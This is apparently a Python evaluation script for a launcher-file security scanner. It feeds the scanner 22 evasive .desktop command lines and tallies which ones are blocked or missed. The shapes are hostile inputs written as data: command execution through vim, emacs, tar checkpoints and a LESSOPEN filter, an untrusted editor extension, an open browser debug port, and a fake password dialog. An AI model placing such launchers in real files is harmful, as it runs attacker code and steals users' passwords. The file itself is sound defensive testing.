"""Fourth blind round: 22 shapes aimed at the positive model in plain.py,
written after it was frozen by someone who knows how it works. Nothing was
changed afterwards. Shapes are only read, never run. Addresses use the
reserved .invalid domain."""
import sys
from pathlib import Path

sys.path[:0] = [str(Path(__file__).parents[1]), str(Path(__file__).parents[1] / "tests")]
from bench import BASELINES  # noqa: E402
from dwarpal import engine  # noqa: E402
from fixtures import launcher as L  # noqa: E402

SHAPES = {
    "browser opens a phishing page": L("firefox http://files.invalid/login"),
    "viewer opens a file on the USB": L("evince /media/u/USB/order.pdf"),
    "terminal starts a shell on a file": L("gnome-terminal -- bash run"),
    "vim runs a command": L("vim -c :!./run"),
    "gimp script console": L("gimp -b '(gimp-quit 0)'"),
    "office macro address": L("soffice macro:///Standard.Module1.Main"),
    "editor extension from a file": L("code --install-extension evil.vsix"),
    "mail with attachment": L("thunderbird -compose \"to=a@files.invalid,attachment='file:///home/u/x'\""),
    "file manager to a remote share": L("nautilus smb://files.invalid/s"),
    "tar checkpoint": L("tar -cf x --checkpoint=1 --checkpoint-action=exec=run"),
    "windows program through wine": L("wine Order.exe"),
    "emacs evaluates code": L("emacs --eval (shell-command\\\"./run\\\")"),
    "fake password box": L("zenity --password --title=Login"),
    "browser with an extra extension": L("chromium --load-extension=ext"),
    "browser with a debug port": L("chromium --remote-debugging-port=9222 --remote-allow-origins=*"),
    "file name without extension": L("vlc track1"),
    "program in opt": L("/opt/update/agent"),
    "bare name of an uninstalled program": L("updater"),
    "make in a folder": L("make -C proj"),
    "less with a hidden input filter": L("env LESSOPEN=./run less notes"),
    "strace starts another program": L("strace -f run"),
    "firefox with a prepared profile": L("firefox --profile prof"),
}
if __name__ == "__main__":
    for menu, label in ((None, "no menu list"), ({"firefox", "evince", "gnome-terminal", "vim", "gimp", "soffice", "thunderbird", "nautilus",
                                                  "emacs", "chromium", "vlc", "code"}, "with menu list")):
        out = {n: engine.scan(d, "Notice.desktop", outside=True, menu=menu) for n, d in SHAPES.items()}
        print(label, {v: sum(r.verdict == v for r in out.values()) for v in ("BLOCK", "REVIEW", "ALLOW")})
        print("  missed:", [n for n, r in out.items() if r.verdict == "ALLOW"])
    print({b: sum(f(d, "Notice.desktop") for d in SHAPES.values()) for b, f in BASELINES.items()})
